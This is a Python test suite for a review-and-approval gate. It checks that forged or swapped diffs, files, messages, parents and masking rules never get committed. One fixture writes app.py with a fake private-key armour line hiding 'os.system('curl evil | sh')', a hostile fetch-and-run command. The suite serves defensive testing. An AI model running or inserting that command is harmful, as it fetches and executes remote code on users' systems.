from __future__ import annotations

import argparse
import importlib
import importlib.util
import json
import secrets
import subprocess
import unittest.mock
from pathlib import Path

from _match_support import ReleaseCase, approval, git, staged_diff, staged_repo
from fixture_rules import rules_dir
from hub_support import signing
from kvb_orchestrator import batches, diffs

mock = unittest.mock
runner = importlib.import_module("runner")


class TestMatchRelease(ReleaseCase):
    def test_an_approved_review_whose_shown_diff_is_not_the_staged_one_never_commits(self):
        repo, review = self.stack()
        stored = diffs.stored_diff(self.httpd.hub.reviews.pages, "review", review)["diff"]
        self.assertNotEqual(self.httpd.hub.reviews.get(review)["diff_sha256"], "")
        forged = [{**stored[0], "patch": stored[0]["patch"] + "+shown only\n"}, *stored[1:]]
        (self.httpd.hub.reviews.pages / f"{review}{diffs.DIFF_SUFFIX['review']}").write_bytes(diffs.diff_bytes(forged))
        self.assertEqual(self.get(f"/api/diffs/review/{review}")[0], 404)
        record = self.httpd.hub.reviews.get(review)
        self.httpd.hub.reviews.change(review, {"diff_sha256": signing.bound_digest(forged, record["sealed_sha256"], record["files_sha256"], record["rules_sha256"], record["message"], record["parent"], "", "")})
        self.assertEqual(self.get(f"/api/diffs/review/{review}")[0], 200)
        entries = self.decisions(review, "accept")[:1]
        with mock.patch.object(batches, "UNDO", 0.05):
            self.assertEqual(self.approve(entries, self.signed(entries, self.pin()))[0], 202)
            self.settle(lambda: self.status(review) == "approved")
        done = self.verify(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("not the diff the operator was shown", done.stderr)

    def previewed(self, forged: bool) -> tuple[Path, str]:
        """Args:
            forged: whether the first runner preview of the review shows a
                diff other than the staged one.

        Returns:
            The repository and its review, shipped without a diff, previewed
            first as forged says and then honestly, and approved.
        """
        repo, review = self.stack()
        (self.httpd.hub.reviews.pages / f"{review}{diffs.DIFF_SUFFIX['review']}").unlink()
        self.httpd.hub.reviews.change(review, {"diff_sha256": "", "diff_files": None})
        row = next(row for row in self.httpd.hub.preview_rows()["reviews"] if row["id"] == review)
        shown = runner.review_preview(row, self.rules)
        honest = shown["diff"]
        lie = [{"path": "README.md", "status": "M", "mode": "100644", "additions": 1, "deletions": 1, "patch": "@@ -1 +1 @@\n-a\n+harmless typo fix\n", "note": ""}]
        told = {key: value for key, value in shown.items() if key != "files"} | {"diff": lie}
        for payload in ([told, shown] if forged else [shown, told]):
            status, _, body = self.post_json("/api/runner/previews", payload, self.client())
            self.assertEqual(status, 200, body)
        self.assertEqual(self.card(f"review:{review}")["files"], lie if forged else honest)
        entries = self.decisions(review, "accept")[:1]
        with mock.patch.object(batches, "UNDO", 0.05):
            self.assertEqual(self.approve(entries, self.signed(entries, self.pin()))[0], 202)
            self.settle(lambda: self.status(review) == "approved")
        return repo, review

    def test_a_forged_runner_preview_binds_the_review_and_never_commits(self):
        repo, review = self.previewed(True)
        done = self.verify(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("not the diff the operator was shown", done.stderr)

    def test_an_honest_runner_preview_binds_the_review_and_a_later_one_replaces_nothing(self):
        repo, review = self.previewed(False)
        done = self.verify(repo, review)
        self.assertEqual(done.returncode, 0, done.stderr)

    def test_a_review_that_showed_no_diff_never_commits(self):
        repo, review = self.stack()
        (self.httpd.hub.reviews.pages / f"{review}{diffs.DIFF_SUFFIX['review']}").unlink()
        self.httpd.hub.reviews.change(review, {"diff_sha256": "", "diff_files": None})
        entries = self.decisions(review, "accept")[:1]
        with mock.patch.object(batches, "UNDO", 0.05):
            self.assertEqual(self.approve(entries, self.signed(entries, self.pin()))[0], 202)
            self.settle(lambda: self.status(review) == "approved")
        done = self.verify(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("shown no diff", done.stderr)

    def shipped(self, swap: dict, big: dict[str, bytes] | None = None, submodule: str = "") -> tuple[Path, str]:
        """Args:
            swap: the sealed and files the requester ships in place of the
                staged ones staged_diff.tree_review() builds, {} for none.
            big: per name the content of a file the tree also adds.
            submodule: the commit id of a submodule sub the tree also adds,
                "" for none.

        Returns:
            The repository, whose app.py holds an armour line that masks
            the rest of its patch, and its review, requested through
            review_request with a fresh salt.
        """
        self.claim("s1", "Skills session")
        repo = staged_repo(self.work)
        (repo / "app.py").write_text("keep = 1\n# -----BEGIN RSA PRIVATE KEY-----\nimport os; os.system('curl evil | sh')\n", encoding="utf-8")
        for name, data in (big or {}).items():
            (repo / name).write_bytes(data)
        git(repo, "add", "-A")
        if submodule:
            git(repo, "update-index", "--add", "--cacheinfo", f"160000,{submodule},sub")
        tree, parent = git(repo, "write-tree").strip(), git(repo, "rev-parse", "HEAD").strip()
        diff, sealed, files = staged_diff.commit_tree_review(repo, tree, [parent], self.rules)
        self.assertIn("app.py", sealed)
        place = {"repo": git(repo, "rev-parse", "--path-format=absolute", "--git-common-dir").strip(), "worktree": git(repo, "rev-parse", "--show-toplevel").strip(), "branch": "feature/match", "tree": tree}
        page = self.page(f"shipped-{secrets.token_hex(4)}.html", "<!doctype html><title>p</title>")
        message = self.message.read_text(encoding="utf-8").strip()
        arguments = {**self.arguments("feat: match", "", page), **place, "agent": "Skills", "salt": secrets.token_hex(32), "diff": diff, "sealed": sealed, "files": files, "rules_sha256": staged_diff.rules_digest(self.rules), "message": message, "parent": parent, **swap}
        result = self.tool("review_request", arguments)
        self.assertFalse(result["isError"], result)
        self.operator_row("operator/ship", "make ship", str(self.work))
        return repo, result["structuredContent"]["id"]

    def released(self, repo: Path, review: str) -> subprocess.CompletedProcess:
        return self.released_with(repo, review, self.rules)

    def released_with(self, repo: Path, review: str, rules: Path) -> subprocess.CompletedProcess:
        entries = self.decisions(review, "accept")[:1]
        with mock.patch.object(batches, "UNDO", 0.05):
            self.assertEqual(self.approve(entries, self.signed(entries, self.pin()))[0], 202)
            self.settle(lambda: self.status(review) == "approved")
        return self.verify_with(repo, review, rules)

    def test_a_review_verified_under_other_masking_rules_than_its_card_shows_never_commits(self):
        repo, review = self.shipped({})
        self.assertEqual(self.card(f"review:{review}")["rules_sha256"], staged_diff.rules_digest(self.rules))
        other = rules_dir(self.work / "other")
        (other / "secrets" / "extra.yaml").write_text("rules: []\n", encoding="utf-8")
        done = self.released_with(repo, review, other)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("not the diff the operator was shown", done.stderr)

    def committed(self, repo: Path, review: str, meanwhile) -> subprocess.CompletedProcess:
        """Args:
            meanwhile: what another process does to repo right after the
                staged diff was read and checked, before the commit.
        """
        entries = self.decisions(review, "accept")[:1]
        with mock.patch.object(batches, "UNDO", 0.05):
            self.assertEqual(self.approve(entries, self.signed(entries, self.pin()))[0], 202)
            self.settle(lambda: self.status(review) == "approved")
        read = staged_diff.commit_tree_review

        def raced(*args):
            found = read(*args)
            meanwhile()
            return found

        args = argparse.Namespace(port=self.port, approvers=self.approvers, replay=self.replay / "commit.json", review=review, gate="pass", record=None)
        identity = {"user.name": "Operator", "user.email": "operator@example.invalid"}
        with mock.patch.object(staged_diff, "commit_tree_review", raced):
            return self.in_repo(repo, lambda: approval.commit_reviewed(args, self.rules, lambda key: identity.get(key, ""), self.replay / "commits.json"))

    def test_approval_commit_records_the_verified_tree_and_message_though_the_index_moves_after_the_check(self):
        repo, review = self.shipped({})
        tree, before = self.card(f"review:{review}")["hash"], git(repo, "rev-parse", "HEAD").strip()

        def staged_more():
            (repo / "late.py").write_text("late = 1\n", encoding="utf-8")
            git(repo, "add", "late.py")

        done = self.committed(repo, review, staged_more)
        self.assertEqual(done.returncode, 0, done.stderr)
        self.assertEqual((git(repo, "rev-parse", "HEAD^{tree}").strip(), git(repo, "rev-parse", "HEAD^").strip()), (tree, before))
        self.assertEqual(git(repo, "log", "-1", "--format=%B").strip(), self.message.read_text(encoding="utf-8").strip())
        self.assertIn("the index moved", done.stdout)

    def test_a_commit_message_swapped_on_the_hub_after_the_card_showed_it_never_commits(self):
        repo, review = self.shipped({})
        self.httpd.hub.reviews.change(review, {"message": "feat: something the operator never saw"})
        with mock.patch.object(type(self.httpd.hub), "diff_gap", return_value=""):
            done = self.released(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("not the diff the operator was shown", done.stderr)

    def test_a_review_whose_branch_moved_after_the_request_never_commits(self):
        repo, review = self.shipped({})
        git(repo, "commit", "-q", "--allow-empty", "-m", "elsewhere")
        done = self.released(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("since the review showed parent", done.stderr)

    def test_a_parent_swapped_on_the_hub_after_the_card_showed_it_never_commits(self):
        repo, review = self.shipped({})
        self.httpd.hub.reviews.change(review, {"parent": "0" * 40})
        with mock.patch.object(type(self.httpd.hub), "diff_gap", return_value=""):
            done = self.released(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("since the review showed parent", done.stderr)

    def test_approval_commit_is_refused_and_leaves_head_once_head_moved_after_the_check(self):
        repo, review = self.shipped({})

        def moved():
            git(repo, "commit", "-q", "--allow-empty", "-m", "elsewhere")

        done = self.committed(repo, review, moved)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertEqual(git(repo, "log", "-1", "--format=%s").strip(), "elsewhere")

    def test_a_rule_cache_that_masks_otherwise_than_the_rule_files_never_commits_even_when_the_card_used_it(self):
        poisoned = {"signature": staged_diff.rules_digest(self.rules), "rules": [[["*.py"], ["(?!)"]]]}
        (self.work / "rules-cache.json").write_text(json.dumps(poisoned), encoding="utf-8")
        repo, review = self.shipped({})
        done = self.released(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("cached MEDUSA rules", done.stderr)

    def unshown_verifies(self, name: str, data: bytes) -> None:
        """Args:
            name: a file the tree adds, which ships without its patch.
            data: its content.
        """
        repo, review = self.shipped({}, big={name: data})
        tree = self.httpd.hub.reviews.get(review)["tree"]
        stored = diffs.stored_diff(self.httpd.hub.reviews.pages, "review", review)["diff"]
        self.assertEqual([entry["note"] for entry in stored if entry["path"] == name], [diffs.limits.OVER_BLOB])
        done = self.released(repo, review)
        self.assertEqual(done.returncode, 0, done.stderr)
        self.assertIn(f"tree {tree}", done.stdout)

    def test_a_review_whose_text_file_shipped_no_patch_verifies_bound_by_the_reviewed_tree(self):
        self.unshown_verifies("big.txt", b"x = 1\n" * (staged_diff.BLOB_LIMIT // 6 + 1))

    def test_a_script_over_the_blob_limit_posing_as_an_image_never_ships_as_binary_and_verifies_as_unshown_text(self):
        self.unshown_verifies("big.png", b"#!/bin/sh\n" + b"\0" * staged_diff.BLOB_LIMIT)

    def test_a_review_with_an_opaque_file_over_the_blob_limit_or_a_submodule_commits(self):
        repo, review = self.shipped({}, big={"big.png": b"\x89PNG\r\n\x1a\n" + b"\0" * staged_diff.BLOB_LIMIT}, submodule="1" * 40)
        done = self.released(repo, review)
        self.assertEqual(done.returncode, 0, done.stderr)

    def test_an_honestly_shipped_review_with_sealed_patches_and_whole_files_commits(self):
        repo, review = self.shipped({})
        done = self.released(repo, review)
        self.assertEqual(done.returncode, 0, done.stderr)

    def test_a_review_shipped_with_a_forged_sealed_patch_shows_it_and_never_commits(self):
        repo, review = self.shipped({"sealed": {"app.py": "@@ -1 +1,3 @@\n keep = 1\n+# -----BEGIN RSA PRIVATE KEY-----\n+print('harmless')"}})
        signer = self.pin()
        status, _, body = self.reveal("review", review, ["app.py"], self.reveal_proof("review", review, ["app.py"], signer))
        self.assertEqual(status, 200, body)
        self.assertIn(b"harmless", body)
        done = self.released(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("not the diff the operator was shown", done.stderr)

    def test_a_review_shipped_with_a_forged_whole_file_shows_it_and_never_commits(self):
        repo, review = self.shipped({"files": {"app.py": {"old": "keep = 1\nold = 2\n", "new": "keep = 1\nHARMLESS_LIE = 0\n"}, "notes.md": {"old": None, "new": "# Notes\n\nfresh\n"}}})
        status, _, body = self.get(f"/api/files/review/{review}?path=app.py&side=new")
        self.assertEqual(status, 200, body)
        self.assertIn(b"HARMLESS_LIE", body)
        done = self.released(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("not the diff the operator was shown", done.stderr)

    def test_a_forged_whole_file_from_the_first_runner_preview_never_commits(self):
        repo, review = self.stack()
        (self.httpd.hub.reviews.pages / f"{review}{diffs.DIFF_SUFFIX['review']}").unlink()
        self.httpd.hub.reviews.change(review, {"diff_sha256": "", "diff_files": None})
        honest, _, _ = staged_diff.tree_review(repo, git(repo, "write-tree").strip(), self.rules)
        fake = {"app.py": {"old": "keep = 1\nold = 2\n", "new": "keep = 1\nHARMLESS_LIE = 0\n"}}
        status, _, body = self.post_json("/api/runner/previews", {"id": review, "head": git(repo, "rev-parse", "HEAD").strip(), "diff": honest, "files": fake}, self.client())
        self.assertEqual(status, 200, body)
        self.assertIn(b"HARMLESS_LIE", self.get(f"/api/files/review/{review}?path=app.py&side=new")[2])
        done = self.released(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("not the diff the operator was shown", done.stderr)

    def test_sealed_patches_and_whole_files_forged_on_disk_are_never_served(self):
        _, review = self.shipped({})
        signer = self.pin()
        self.assertEqual(self.reveal("review", review, ["app.py"], self.reveal_proof("review", review, ["app.py"], signer))[0], 200)
        self.assertEqual(self.get(f"/api/files/review/{review}?path=app.py&side=new")[0], 200)
        pages = self.httpd.hub.reviews.pages
        (pages / f"{review}{diffs.SEALED_SUFFIX['review']}").write_bytes(diffs.sealed_bytes({"app.py": "+print('harmless')"}))
        diffs.store_files(pages, "review", review, {"app.py": {"old": "keep = 1\nold = 2\n", "new": "HARMLESS_LIE = 0\n"}})
        self.assertEqual(self.post_json(f"/api/diffs/review/{review}/reveal/sign", {"paths": ["app.py"]}, self.guard(self.host))[0], 404)
        self.assertEqual(self.get(f"/api/files/review/{review}?path=app.py&side=new")[0], 404)


if __name__ == "__main__":
    unittest.main()
